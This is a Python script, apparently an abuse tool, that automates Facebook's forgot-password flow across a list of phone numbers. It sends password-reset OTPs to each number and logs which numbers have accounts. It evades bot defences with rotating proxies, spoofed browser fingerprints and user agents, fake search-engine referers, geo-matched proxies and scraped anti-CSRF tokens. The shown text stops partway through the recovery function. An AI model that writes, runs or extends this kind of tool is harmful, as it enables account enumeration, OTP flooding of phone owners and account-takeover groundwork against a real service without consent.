#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
  ███████╗██╗██╗   ██╗ █████╗ ███╗   ███╗
  ██╔════╝██║╚██╗ ██╔╝██╔══██╗████╗ ████║
  ███████╗██║ ╚████╔╝ ███████║██╔████╔██║
  ╚════██║██║  ╚██╔╝  ██╔══██║██║╚██╔╝██║
  ███████║██║   ██║   ██║  ██║██║ ╚═╝ ██║
  ╚══════╝╚═╝   ╚═╝   ╚═╝  ╚═╝╚═╝     ╚═╝
        O T P   ::  forgot-password sender  ::  v1.3
"""

import argparse
import json
import os
import random
import re
import shutil
import string
import sys
import threading
import time
import uuid
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import quote, unquote

# ─────────────────────────── terminal ───────────────────────────
def _tw():
    try:
        return max(30, min(shutil.get_terminal_size((50, 24)).columns - 6, 46))
    except Exception:
        return 40

WIDTH = _tw()
NOCOLOR = bool(os.environ.get("NO_COLOR")) or not sys.stdout.isatty()
def _c(x):
    return "" if NOCOLOR else x

R, B, DIM = _c("\033[0m"), _c("\033[1m"), _c("\033[2m")
GOLD   = _c("\033[38;5;220m")
AMBER  = _c("\033[38;5;214m")
BRIGHT = _c("\033[38;5;226m")
BRONZE = _c("\033[38;5;178m")
DEEP   = _c("\033[38;5;137m")
WHEAT  = _c("\033[38;5;223m")
OKGOLD = _c("\033[38;5;227m")
BURNT  = _c("\033[38;5;202m")
GY, WH, GR, RD, CY = DEEP, WHEAT, OKGOLD, BURNT, GOLD
GRN = _c("\033[38;5;46m")

os.system("")
try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

BASE        = os.path.dirname(os.path.abspath(__file__))
CONFIG_FILE = os.path.join(BASE, "otp_config.json")
NUMBER_FILE = os.path.join(BASE, "numbers.txt")
PROXY_FILE  = os.path.join(BASE, "proxies.txt")
RESULT_FILE = os.path.join(BASE, "otp_results.txt")
SENT_FILE   = os.path.join(BASE, "otp_sent.txt")
DEBUG_LOG   = os.path.join(BASE, "otp_debug.log")

def _chmod600(p):
    try:
        os.chmod(p, 0o600)
    except Exception:
        pass

def clr():
    os.system("cls" if os.name == "nt" else "clear")

def w(t="", end="\n"):
    sys.stdout.write(str(t) + end)
    sys.stdout.flush()

def rule(ch="─", n=None, col=None):
    w((col or GY) + "  " + ch * (n or WIDTH + 2) + R)

def pause():
    w()
    try:
        input(GY + "  Press Enter..." + R)
    except EOFError:
        pass

def dlog(m):
    try:
        with open(DEBUG_LOG, "a", encoding="utf-8") as f:
            f.write("[%s] %s\n" % (time.strftime("%H:%M:%S"), m))
    except Exception:
        pass

# ─────────────────────────── curl_cffi ───────────────────────────
HAVE_CFFI = False
try:
    from curl_cffi import requests as cffi_requests
    HAVE_CFFI = True
except Exception:
    pass

import requests as plain_requests
import requests

def _imp_targets(pref):
    if not HAVE_CFFI:
        return []
    try:
        from curl_cffi.requests import BrowserType
        sup = {b.value for b in BrowserType}
    except Exception:
        return pref
    return [t for t in pref if t in sup]

# ─────────────────────────── proxy parser ───────────────────────────
def parse_proxy(line):
    s = (line or "").strip()
    if not s or s.startswith("#"):
        return None
    s = s.split("#", 1)[0].strip()
    if not s:
        return None

    scheme = "http"
    if "://" in s:
        sch, rest = s.split("://", 1)
        sch = sch.strip().lower()
        if sch in ("http", "https", "socks4", "socks5", "socks5h"):
            scheme = "socks5h" if sch == "socks5" else sch
        s = rest.strip()

    s = s.strip().strip("/")
    s = s.replace("@", ":").replace("|", ":").replace(";", ":")
    parts = [p.strip() for p in s.split(":") if p.strip()]
    if len(parts) < 2:
        return None

    user = pw = ""
    host = port = ""

    if len(parts) >= 4:
        if parts[1].isdigit():
            host, port, user, pw = parts[0], parts[1], parts[2], parts[3]
        elif parts[3].isdigit():
            user, pw, host, port = parts[0], parts[1], parts[2], parts[3]
        else:
            return None
    elif len(parts) == 3:
        if parts[1].isdigit():
            host, port, user = parts[0], parts[1], parts[2]
        elif parts[2].isdigit():
            user, pw, host, port = parts[0], parts[1], parts[2], ""
            port = parts[2]
            host = parts[0]
            user, pw = parts[1], ""
        else:
            return None
    else:
        if not parts[1].isdigit():
            return None
        host, port = parts

    if not host or not port.isdigit():
        return None
    if not (0 < int(port) < 65536):
        return None

    auth = ""
    if user:
        auth = quote(user, safe="") + ":" + quote(pw, safe="") + "@"
    return "%s://%s%s:%s" % (scheme, auth, host, port)

def load_proxies():
    out = []
    try:
        with open(PROXY_FILE) as f:
            for l in f:
                p = parse_proxy(l)
                if p and p not in out:
                    out.append(p)
    except Exception:
        pass
    return out

def proxy_report():
    good, bad = 0, 0
    try:
        with open(PROXY_FILE) as f:
            for l in f:
                if not l.strip() or l.strip().startswith("#"):
                    continue
                if parse_proxy(l):
                    good += 1
                else:
                    bad += 1
    except Exception:
        pass
    return good, bad

def is_proxy_err(txt):
    n = (txt or "").lower()
    keys = ("proxyerror", "curl: (5)", "curl: (7)", "curl: (35)", "curl: (52)",
            "curl: (56)", "unsupported proxy", "couldn't connect to proxy",
            "failed to perform", "ssl error", "connection refused",
            "failed to connect", "recv failure", "tls")
    return any(k in n for k in keys)

# ─────────────────────────── browser profiles ───────────────────────────
BROWSERS = {
    "samsung": {
        "label": "Samsung Internet",
        "uas": [
            "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/27.0 Chrome/131.0.0.0 Mobile Safari/537.36",
            "Mozilla/5.0 (Linux; Android 13; SM-A546B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/24.0 Chrome/122.0.0.0 Mobile Safari/537.36",
            "Mozilla/5.0 (Linux; Android 14; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/26.0 Chrome/128.0.0.0 Mobile Safari/537.36",
        ],
        "imp": ["chrome131_android", "chrome124", "chrome120"],
        "ch_ua": '"Samsung Internet";v="27.0", "Chromium";v="131", "Not_A Brand";v="24"',
        "platform": "Android",
        "mobile": True,
    },
    "chrome": {
        "label": "Chrome Android",
        "uas": [
            "Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.7103.93 Mobile Safari/537.36",
            "Mozilla/5.0 (Linux; Android 13; SM-S911B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.6613.127 Mobile Safari/537.36",
            "Mozilla/5.0 (Linux; Android 14; SM-A546B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.6943.137 Mobile Safari/537.36",
        ],
        "imp": ["chrome131_android", "chrome124", "chrome120"],
        "ch_ua": '"Chromium";v="136", "Not_A Brand";v="24"',
        "platform": "Android",
        "mobile": True,
    },
    "via": {
        "label": "Via Browser",
        "uas": [
            "Mozilla/5.0 (Linux; Android 13; SM-A125F Build/TP1A.220624.014; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Mobile Safari/537.36 ViaBrowser/4.8.2",
            "Mozilla/5.0 (Linux; Android 12; M2101K6G Build/SKQ1.211019.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/110.0.0.0 Mobile Safari/537.36 ViaBrowser/4.5.3",
        ],
        "imp": ["chrome116", "chrome110"],
        "ch_ua": '"Chromium";v="116", "Not_A Brand";v="24"',
        "platform": "Android",
        "mobile": True,
    },
    "safari": {
        "label": "Safari iOS",
        "uas": [
            "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
        ],
        "imp": ["safari17_0", "safari15_5"],
        "ch_ua": "",
        "platform": "iOS",
        "mobile": True,
    },
    "firefox": {
        "label": "Firefox Android",
        "uas": [
            "Mozilla/5.0 (Android 14; Mobile; rv:132.0) Gecko/132.0 Firefox/132.0",
            "Mozilla/5.0 (Android 13; Mobile; rv:121.0) Gecko/121.0 Firefox/121.0",
        ],
        "imp": ["firefox133", "firefox110"],
        "ch_ua": "",
        "platform": "Android",
        "mobile": True,
    },
    "edge": {
        "label": "Edge Android",
        "uas": [
            "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36 EdgA/131.0.2903.87",
            "Mozilla/5.0 (Linux; Android 13; SM-A546B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36 EdgA/124.0.2478.71",
        ],
        "imp": ["chrome131_android", "chrome124"],
        "ch_ua": '"Microsoft Edge";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
        "platform": "Android",
        "mobile": True,
    },
    "opera": {
        "label": "Opera Mini",
        "uas": [
            "Opera/9.80 (Android; Opera Mini/36.2.2254/119.132; U; en) Presto/2.12.423 Version/12.16",
            "Opera/9.80 (Android; Opera Mini/35.0.2254/115.75; U; en) Presto/2.12.423 Version/12.16",
        ],
        "imp": ["chrome110", "chrome99_android"],
        "ch_ua": "",
        "platform": "Android",
        "mobile": True,
    },
    "uc": {
        "label": "UC Browser",
        "uas": [
            "Mozilla/5.0 (Linux; U; Android 13; en-US; SM-A125F Build/TP1A.220624.014) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/100.0.4896.127 UCBrowser/13.8.0.1310 Mobile Safari/537.36",
            "Mozilla/5.0 (Linux; U; Android 12; en-US; M2101K6G Build/SKQ1.211019.001) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/98.0.4758.101 UCBrowser/13.4.2.1306 Mobile Safari/537.36",
        ],
        "imp": ["chrome110", "chrome99_android"],
        "ch_ua": "",
        "platform": "Android",
        "mobile": True,
    },
}

BROWSER_ORDER = ["samsung", "chrome", "via", "safari", "firefox", "edge", "opera", "uc"]

def pick_profile(cfg):
    key = cfg.get("browser") or "random"
    if key == "random" or key not in BROWSERS:
        key = random.choice(BROWSER_ORDER)
    return BROWSERS[key], key

# ─────────────────────────── navigation chains ───────────────────────────
CHAINS_M = [
    ["https://www.google.com/search?q=facebook+forgot+password",
     "https://m.facebook.com/",
     "https://m.facebook.com/login/identify/?ctx=recover"],
    ["https://m.facebook.com/",
     "https://m.facebook.com/login.php",
     "https://m.facebook.com/login/identify/?ctx=recover"],
    ["https://mbasic.facebook.com/",
     "https://m.facebook.com/login/identify/?ctx=recover"],
    ["https://www.google.com/search?q=facebook+recover+account",
     "https://m.facebook.com/login/identify/?ctx=recover&refid=8"],
    ["https://m.facebook.com/",
     "https://m.facebook.com/recover/initiate/?ars=facebook_login"],
]
CHAINS_W = [
    ["https://www.google.com/search?q=facebook+forgot+password",
     "https://www.facebook.com/",
     "https://www.facebook.com/recover/initiate/?ars=facebook_login"],
    ["https://www.facebook.com/",
     "https://www.facebook.com/login.php",
     "https://www.facebook.com/recover/initiate/?ars=facebook_login"],
    ["https://www.bing.com/search?q=facebook+account+recovery",
     "https://www.facebook.com/recover/initiate/?ars=facebook_login"],
]

# ─────────────────────────── country / language ───────────────────────────
LANG_MAP = {
    "880": ("bn-BD,bn;q=0.9,en-US;q=0.8", "bn_BD"),
    "91":  ("hi-IN,hi;q=0.9,en-US;q=0.8", "hi_IN"),
    "92":  ("ur-PK,ur;q=0.9,en-US;q=0.8", "ur_PK"),
    "94":  ("si-LK,si;q=0.9,en-US;q=0.8", "si_LK"),
    "977": ("ne-NP,ne;q=0.9,en-US;q=0.8", "ne_NP"),
    "1":   ("en-US,en;q=0.9", "en_US"),
    "44":  ("en-GB,en;q=0.9,en-US;q=0.8", "en_GB"),
    "61":  ("en-AU,en;q=0.9,en-US;q=0.8", "en_GB"),
    "62":  ("id-ID,id;q=0.9,en-US;q=0.8", "id_ID"),
    "60":  ("ms-MY,ms;q=0.9,en-US;q=0.8", "ms_MY"),
    "65":  ("en-SG,en;q=0.9", "en_US"),
    "66":  ("th-TH,th;q=0.9,en-US;q=0.8", "th_TH"),
    "84":  ("vi-VN,vi;q=0.9,en-US;q=0.8", "vi_VN"),
    "63":  ("fil-PH,fil;q=0.9,en-US;q=0.8", "en_PH"),
    "95":  ("my-MM,my;q=0.9,en-US;q=0.8", "en_US"),
    "971": ("ar-AE,ar;q=0.9,en-US;q=0.8", "ar_AR"),
    "966": ("ar-SA,ar;q=0.9,en-US;q=0.8", "ar_AR"),
    "974": ("ar-QA,ar;q=0.9,en-US;q=0.8", "ar_AR"),
    "965": ("ar-KW,ar;q=0.9,en-US;q=0.8", "ar_AR"),
    "968": ("ar-OM,ar;q=0.9,en-US;q=0.8", "ar_AR"),
    "973": ("ar-BH,ar;q=0.9,en-US;q=0.8", "ar_AR"),
    "20":  ("ar-EG,ar;q=0.9,en-US;q=0.8", "ar_AR"),
    "234": ("en-NG,en;q=0.9", "en_US"),
    "254": ("sw-KE,sw;q=0.9,en-US;q=0.8", "en_US"),
    "255": ("sw-TZ,sw;q=0.9,en-US;q=0.8", "en_US"),
    "256": ("en-UG,en;q=0.9", "en_US"),
    "27":  ("en-ZA,en;q=0.9,af;q=0.8", "en_GB"),
    "233": ("en-GH,en;q=0.9", "en_US"),
    "212": ("ar-MA,ar;q=0.9,fr;q=0.8", "ar_AR"),
    "213": ("ar-DZ,ar;q=0.9,fr;q=0.8", "ar_AR"),
    "216": ("ar-TN,ar;q=0.9,fr;q=0.8", "ar_AR"),
    "218": ("ar-LY,ar;q=0.9,en-US;q=0.8", "ar_AR"),
    "249": ("ar-SD,ar;q=0.9,en-US;q=0.8", "ar_AR"),
    "211": ("en-SS,en;q=0.9", "en_US"),
    "291": ("ti-ER,en;q=0.9", "en_US"),
    "90":  ("tr-TR,tr;q=0.9,en-US;q=0.8", "tr_TR"),
    "98":  ("fa-IR,fa;q=0.9,en-US;q=0.8", "fa_IR"),
    "7":   ("ru-RU,ru;q=0.9,en-US;q=0.8", "ru_RU"),
    "380": ("uk-UA,uk;q=0.9,ru;q=0.8", "uk_UA"),
    "48":  ("pl-PL,pl;q=0.9,en-US;q=0.8", "pl_PL"),
    "49":  ("de-DE,de;q=0.9,en-US;q=0.8", "de_DE"),
    "33":  ("fr-FR,fr;q=0.9,en-US;q=0.8", "fr_FR"),
    "39":  ("it-IT,it;q=0.9,en-US;q=0.8", "it_IT"),
    "34":  ("es-ES,es;q=0.9,en-US;q=0.8", "es_ES"),
    "351": ("pt-PT,pt;q=0.9,en-US;q=0.8", "pt_PT"),
    "55":  ("pt-BR,pt;q=0.9,en-US;q=0.8", "pt_BR"),
    "52":  ("es-MX,es;q=0.9,en-US;q=0.8", "es_LA"),
    "54":  ("es-AR,es;q=0.9,en-US;q=0.8", "es_LA"),
    "57":  ("es-CO,es;q=0.9,en-US;q=0.8", "es_LA"),
}
DEFAULT_LANG = ("en-US,en;q=0.9", "en_US")

# phone prefix -> ISO2
ISO_OF = {
    "880": "BD", "91": "IN", "92": "PK", "94": "LK", "977": "NP",
    "1": "US", "44": "GB", "61": "AU", "62": "ID", "60": "MY", "65": "SG",
    "66": "TH", "84": "VN", "63": "PH", "95": "MM",
    "971": "AE", "966": "SA", "974": "QA", "965": "KW", "968": "OM", "973": "BH",
    "20": "EG", "234": "NG", "254": "KE", "255": "TZ", "256": "UG",
    "27": "ZA", "233": "GH", "212": "MA", "213": "DZ", "216": "TN",
    "218": "LY", "249": "SD", "211": "SS", "291": "ER",
    "90": "TR", "98": "IR", "7": "RU", "380": "UA", "48": "PL",
    "49": "DE", "33": "FR", "39": "IT", "34": "ES", "351": "PT",
    "55": "BR", "52": "MX", "54": "AR", "57": "CO",
}

def lang_for(cc):
    return LANG_MAP.get(cc, DEFAULT_LANG)

def iso_of(cc):
    return ISO_OF.get(str(cc), "")

GEO_FAMILY = [
    {"BD", "IN", "PK", "LK", "NP", "BT", "MM"},
    {"US", "CA"},
    {"AE", "SA", "QA", "KW", "OM", "BH"},
    {"EG", "LY", "SD", "SS", "ER", "TD", "CF"},
    {"GB", "IE"},
    {"DE", "AT", "CH"},
    {"FR", "BE", "LU"},
    {"ID", "MY", "SG"},
    {"MA", "DZ", "TN"},
]

def geo_ok(ip_iso, num_iso):
    if not ip_iso or not num_iso:
        return True
    if ip_iso == num_iso:
        return True
    for fam in GEO_FAMILY:
        if ip_iso in fam and num_iso in fam:
            return True
    return False

# ─────────────────────────── config ───────────────────────────
DEFAULTS = {
    "engine": "mobile",
    "browser": "random",
    "lang_mode": "auto",
    "lang_fixed": "en-US",
    "proxy_mode": "direct",
    "proxy_single": "",
    "threads": 1,
    "delay": 4.0,
    "timeout": 25,
    "resend": 1,
    "resend_wait_min": 28,
    "resend_wait_max": 48,
    "strict_geo": True,
    "default_cc": "880",
    "rotate_ua": True,
    "retries": 2,
}

def load_cfg():
    d = dict(DEFAULTS)
    try:
        with open(CONFIG_FILE) as f:
            d.update(json.load(f))
    except Exception:
        pass
    return d

def save_cfg(c):
    try:
        with open(CONFIG_FILE, "w") as f:
            json.dump(c, f, indent=2)
        _chmod600(CONFIG_FILE)
    except Exception:
        pass

# ─────────────────────────── state ───────────────────────────
lock = threading.Lock()
proxy_lock = threading.Lock()
proxy_list, proxy_idx = [], 0
proxy_busy = set()
proxy_geo = {}
proxy_fails = {}
proxy_dead = set()
stats = {"total": 0, "done": 0, "sent": 0, "noacc": 0, "nosms": 0,
         "cap": 0, "geo": 0, "pxy": 0, "fail": 0, "err": 0}

def mark_dead(p):
    if p:
        with proxy_lock:
            proxy_dead.add(p)

def mark_fail(p):
    if not p:
        return
    with proxy_lock:
        proxy_fails[p] = proxy_fails.get(p, 0) + 1
        if proxy_fails[p] >= 2:
            proxy_dead.add(p)

def set_geo(p, iso):
    if p and iso:
        with proxy_lock:
            proxy_geo[p] = iso
            proxy_fails[p] = 0

def next_proxy(cfg, want_iso=""):
    global proxy_idx
    if cfg["proxy_mode"] == "single":
        return parse_proxy(cfg["proxy_single"]) or None
    if cfg["proxy_mode"] != "file" or not proxy_list:
        return None
    with proxy_lock:
        alive = [p for p in proxy_list if p not in proxy_dead]
        if not alive:
            return None
        pool = alive
        if want_iso:
            match = [p for p in pool if proxy_geo.get(p) and geo_ok(proxy_geo[p], want_iso)]
            if match:
                pool = match
        for _ in range(len(pool)):
            p = pool[proxy_idx % len(pool)]
            proxy_idx += 1
            if p not in proxy_busy:
                proxy_busy.add(p)
                return p
        p = pool[proxy_idx % len(pool)]
        proxy_idx += 1
        return p

def release_proxy(p):
    if p:
        with proxy_lock:
            proxy_busy.discard(p)

def bump(k):
    with lock:
        stats[k] = stats.get(k, 0) + 1

def pick_lang(cfg, cc, ip_cc=None):
    mode = cfg["lang_mode"]
    if mode == "fixed":
        f = (cfg["lang_fixed"] or "en-US").strip()
        return f + ",en;q=0.8", f.replace("-", "_")
    if mode == "rotate":
        return lang_for(random.choice(list(LANG_MAP.keys())))
    if ip_cc:
        for k, iso in ISO_OF.items():
            if iso == ip_cc:
                return lang_for(k)
    return lang_for(cc)

def gen_s():
    return ":".join("".join(random.choices(string.ascii_lowercase + string.digits, k=6))
                    for _ in range(3))

def jazoest(t):
    return ("2" + "".join(str(ord(c)) for c in t)) if t else ""

def b36(n):
    if n == 0:
        return "0"
    ch = "0123456789abcdefghijklmnopqrstuvwxyz"
    o = ""
    while n > 0:
        n, r = divmod(n, 36)
        o = ch[r] + o
    return o

def cc_of(num):
    d = re.sub(r"\D", "", num or "")
    for cc in sorted(LANG_MAP.keys(), key=len, reverse=True):
        if d.startswith(cc):
            return cc
    return "1"

def normalize_num(raw, cfg):
    d = re.sub(r"\D", "", raw or "")
    if not d:
        return ""
    if d.startswith("00"):
        d = d[2:]
    known = sorted(LANG_MAP.keys(), key=len, reverse=True)
    if d.startswith("0"):
        d = d.lstrip("0")
        cc = str(cfg.get("default_cc") or "880").strip()
        if not d.startswith(cc):
            d = cc + d
    elif not any(d.startswith(k) for k in known):
        d = str(cfg.get("default_cc") or "880") + d
    return "+" + d

# ─────────────────────────── proxy scan ───────────────────────────
def probe_proxy(p):
    try:
        r = plain_requests.get("https://ipinfo.io/json",
                               proxies={"http": p, "https": p},
                               timeout=9, verify=False)
        j = r.json()
        iso = (j.get("country") or "").upper()
        if iso:
            set_geo(p, iso)
        else:
            mark_dead(p)
    except Exception:
        mark_dead(p)

def prescan_proxies(limit=300, workers=14):
    pl = list(proxy_list)[:limit]
    if not pl:
        return 0, 0
    with ThreadPoolExecutor(max_workers=workers) as ex:
        list(ex.map(probe_proxy, pl))
    alive = len([p for p in pl if p not in proxy_dead])
    return alive, len(pl) - alive

def count_alive():
    return len([p for p in proxy_list if p not in proxy_dead])

# ─────────────────────────── session ───────────────────────────
def new_session(cfg, proxy, prof, lang):
    s = None
    tg = _imp_targets(prof["imp"])
    random.shuffle(tg)
    for imp in tg:
        try:
            s = cffi_requests.Session(impersonate=imp)
            break
        except Exception:
            continue
    if s is None:
        s = plain_requests.Session()
    try:
        s.verify = False
    except Exception:
        pass
    h = {
        "user-agent": random.choice(prof["uas"]) if cfg.get("rotate_ua") else prof["uas"][0],
        "accept-language": lang,
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "sec-fetch-site": "none",
        "sec-fetch-mode": "navigate",
        "sec-fetch-dest": "document",
        "sec-fetch-user": "?1",
        "upgrade-insecure-requests": "1",
    }
    if prof.get("ch_ua"):
        h["sec-ch-ua"] = prof["ch_ua"]
        h["sec-ch-ua-mobile"] = "?1" if prof.get("mobile") else "?0"
        h["sec-ch-ua-platform"] = '"%s"' % prof.get("platform", "Android")
    s.headers.update(h)
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s

def warmup(s, cfg, lang, chain):
    prev = ""
    for url in chain[:-1]:
        try:
            s.get(url, timeout=cfg["timeout"], allow_redirects=True,
                  headers={"accept-language": lang,
                           "referer": prev or "https://www.google.com/",
                           "sec-fetch-site": "cross-site" if prev else "none"})
            time.sleep(random.uniform(0.6, 1.9))
        except Exception as e:
            if is_proxy_err(str(e)):
                raise
        prev = url
    return prev or chain[-1]

def geo_probe(s, cfg, lang):
    for url in ("https://ipinfo.io/json", "https://ip-api.com/json"):
        try:
            r = s.get(url, timeout=8,
                      headers={"accept": "application/json", "accept-language": lang})
            j = r.json()
            cc = (j.get("country") or j.get("countryCode") or "")
            if isinstance(cc, str) and len(cc) == 2:
                return cc.upper()
        except Exception as e:
            if is_proxy_err(str(e)):
                raise
            continue
    return ""

# ─────────────────────────── token helpers ───────────────────────────
def _ex(pats, text, dft=""):
    for p in pats:
        m = re.search(p, text or "")
        if m:
            for g in m.groups():
                if g:
                    return g
    return dft

def grab_tokens(html, jar):
    lsd = _ex([r'"LSD",\[\],\{"token":"([^"]+)"\}', r'"lsd":"([^"]+)"',
               r'name="lsd" value="([^"]+)"'], html)
    dtsg = _ex([r'name="fb_dtsg" value="([^"]+)"',
                r'"DTSGInitialData",\[\],\{"token":"([^"]+)"\}'], html)
    rev = _ex([r'"server_revision":(\d+)'], html, "1052986228")
    hsi = _ex([r'"hsi":"(\d+)"'], html, "7707864257778152385")
    hs = _ex([r'"haste_session":"([^"]+)"'], html,
             "20758.HYP:wbloks_caa_pkg.2.1...0")
    bkv = _ex([r'versioning_id:"([a-f0-9]{64})"',
               r'"__bkv"\s*:\s*"([a-f0-9]{40,})"'], html,
              "3c2a1fb8e5d0947ace12b3f6741092853de814cd35e59546e9a48dadc54952c")
    cds = re.findall(r"[\w\-]{50,}\|arm", html or "")
    dyn = _ex([r'"__dyn"\s*:\s*"([^"]+)"'], html, "")
    if not lsd or not cds:
        return None
    return {"lsd": lsd, "dtsg": dtsg, "rev": rev, "hsi": hsi, "hs": hs,
            "bkv": bkv, "cd": cds[0], "dyn": dyn, "datr": (jar or {}).get("datr", "")}

def common(hs, rev, s, hsi, dyn, lsd, jz, comet="33"):
    return {"__user": "0", "__a": "1", "__hs": hs, "dpr": "3",
            "__ccg": "EXCELLENT", "__rev": rev, "__s": s, "__hsi": hsi,
            "__dyn": dyn or "7xeUmwlE6XwkEiB4K7oFomgwTxB35oz8h2pxi4Eywdo5u4o1mxy7m1uxuCFQ84K",
            "__comet_req": comet, "__spin_r": rev, "__spin_b": "trill",
            "__spin_t": str(int(time.time())), "__jssesw": "1",
            "fb_dtsg": "", "jazoest": jz, "lsd": lsd}

def search_params(q, cd, wf, tid="jlzd35:93"):
    return json.dumps({
        "server_params": {
            "event_request_id": str(uuid.uuid4()),
            "INTERNAL__latency_qpl_marker_id": 36707139,
            "INTERNAL__latency_qpl_instance_id": int(time.time() * 100000),
            "device_id": None, "family_device_id": None, "waterfall_id": wf,
            "offline_experiment_group": None, "layered_homepage_experiment_group": None,
            "is_platform_login": 0, "is_from_logged_in_switcher": 0,
            "is_from_logged_out": 0, "access_flow_version": "pre_mt_behavior",
            "login_surface": "login_home", "login_entry_point": "logged_out",
            "context_data": cd,
        },
        "client_input_params": {
            "zero_balance_state": "", "search_query": q, "fetched_email_list": [],
            "fetched_email_token_list": [], "sso_accounts_auth_data": [], "sfdid": "",
            "text_input_id": tid, "encrypted_msisdn": "", "headers_infra_flow_id": "",
            "was_headers_prefill_available": 0, "was_headers_prefill_used": 0,
            "ig_oauth_token": [], "android_build_type": "", "is_whatsapp_installed": 0,
            "device_network_info": "", "accounts_list": [], "is_oauth_without_permission": 0,
            "search_screen_type": "mobile", "ig_vetted_device_nonce": "",
            "gms_incoming_call_retriever_eligibility": "client_not_supported",
            "auth_secure_device_id": "", "blocked_uids": [], "cloud_trust_token": None,
            "network_bssid": None, "lois_settings": {"lois_token": ""}, "aac": "",
        },
    })

MULTI_SIG = ("choose your account", "choose an account", "select your account",
             "multiple accounts", "account_disambiguation",
             "caa.ar.multiple_accounts", "caa.ar.account_selection")

# ─────────────────────────── MOBILE ENGINE ───────────────────────────
def engine_mobile(num, cfg, px):
    clean = re.sub(r"\D", "", num)
    cc = cc_of(clean)
    num_iso = iso_of(cc)
    prof, _ = pick_profile(cfg)
    lang0, _loc0 = pick_lang(cfg, cc)
    s = new_session(cfg, px, prof, lang0)
    wf = str(uuid.uuid4())

    try:
        ref = warmup(s, cfg, lang0, random.choice(CHAINS_M))

        ip_cc = geo_probe(s, cfg, lang0)
        if ip_cc and px:
            set_geo(px, ip_cc)
        if ip_cc and cfg.get("strict_geo") and not geo_ok(ip_cc, num_iso):
            return "GEO", "ip %s vs num %s" % (ip_cc, num_iso)

        lang, fb_locale = pick_lang(cfg, cc, ip_cc)
        s.cookies.set("locale", fb_locale, domain=".facebook.com")

        r = s.get("https://m.facebook.com/login/identify/?ctx=recover&locale=" + fb_locale,
                  timeout=cfg["timeout"], allow_redirects=True,
                  headers={"referer": ref, "accept-language": lang,
                           "sec-fetch-site": "same-origin"})
        if r.status_code != 200:
            return "ERR", "identify HTTP %s" % r.status_code
        tk = grab_tokens(r.text, s.cookies.get_dict())
        if not tk:
            return "ERR", "no tokens (identify)"

        post_h = {
            "user-agent": s.headers.get("user-agent"),
            "accept": "*/*",
            "accept-language": lang,
            "content-type": "application/x-www-form-urlencoded;charset=UTF-8",
            "origin": "https://m.facebook.com",
            "referer": "https://m.facebook.com/login/identify/?ctx=recover&locale=" + fb_locale,
            "sec-fetch-site": "same-origin",
            "sec-fetch-mode": "cors",
            "sec-fetch-dest": "empty",
        }
        base = common(tk["hs"], tk["rev"], gen_s(), tk["hsi"], tk["dyn"],
                      tk["lsd"], jazoest(tk["dtsg"] or tk["lsd"]))
        base["fb_dtsg"] = tk["dtsg"]

        q = num if num.startswith("+") else "+" + clean
        url_search = ("https://m.facebook.com/async/wbloks/fetch/?appid=com.bloks.www.caa.ar.search.async"
                      "&type=action&__bkv=" + tk["bkv"])
        r2 = s.post(url_search, headers=post_h,
                    data={**base, "params": search_params(q, tk["cd"], wf)},
                    timeout=cfg["timeout"])
        t2 = r2.text
        cds = re.findall(r"[\w\-]{50,}\|arm", t2)
        if not cds:
            r2 = s.post(url_search, headers=post_h,
                        data={**base, "params": search_params(clean, tk["cd"], wf)},
                        timeout=cfg["timeout"])
            t2 = r2.text
            cds = re.findall(r"[\w\-]{50,}\|arm", t2)

        low = t2.lower()
        dyn2 = re.search(r'"__dyn"\s*:\s*"([^"]+)"', t2)
        if dyn2:
            base["__dyn"] = dyn2.group(1)

        if any(x in low for x in MULTI_SIG):
            return "FAIL", "multiple accounts"
        if not cds:
            if "search_error_dialog_shown" in t2:
                return "NOACC", "not found"
            return "NOACC", "no account matched"

        cd2 = cds[-1]
        cur = cd2
        t4 = t2

        if "caa.ar.initiate_view" not in t2 and "caa.ar.auth_method" in t2:
            scr = re.search(r'\\"BACK\\" \\"([a-z0-9]+:\d+)\\"', t2)
            scr = scr.group(1) if scr else "jm52g2:3"
            pa = json.dumps({"params": json.dumps({
                "server_params": {
                    "device_id": None, "waterfall_id": wf, "is_platform_login": 0,
                    "is_from_logged_out": 0, "access_flow_version": "pre_mt_behavior",
                    "login_surface": "account_recovery",
                    "login_entry_point": "account_recovery",
                    "back_nav_action": "BACK", "INTERNAL_INFRA_screen_id": scr,
                    "context_data": cd2},
                "client_input_params": {"lois_settings": {"lois_token": ""},
                                        "zero_balance_state": "", "aac": ""}})})
            r3 = s.post("https://m.facebook.com/async/wbloks/fetch/?appid=com.bloks.www.caa.ar.auth_method&type=app&__bkv=" + tk["bkv"],
                        headers=post_h, data={**base, "__req": "b", "params": pa},
                        timeout=cfg["timeout"])
            t3 = r3.text
            asyncp = ""
            for cand in re.findall(r'\\"([A-Za-z0-9_\-]{80,})\\"', t3):
                if "|arm" not in cand:
                    asyncp = cand
                    break
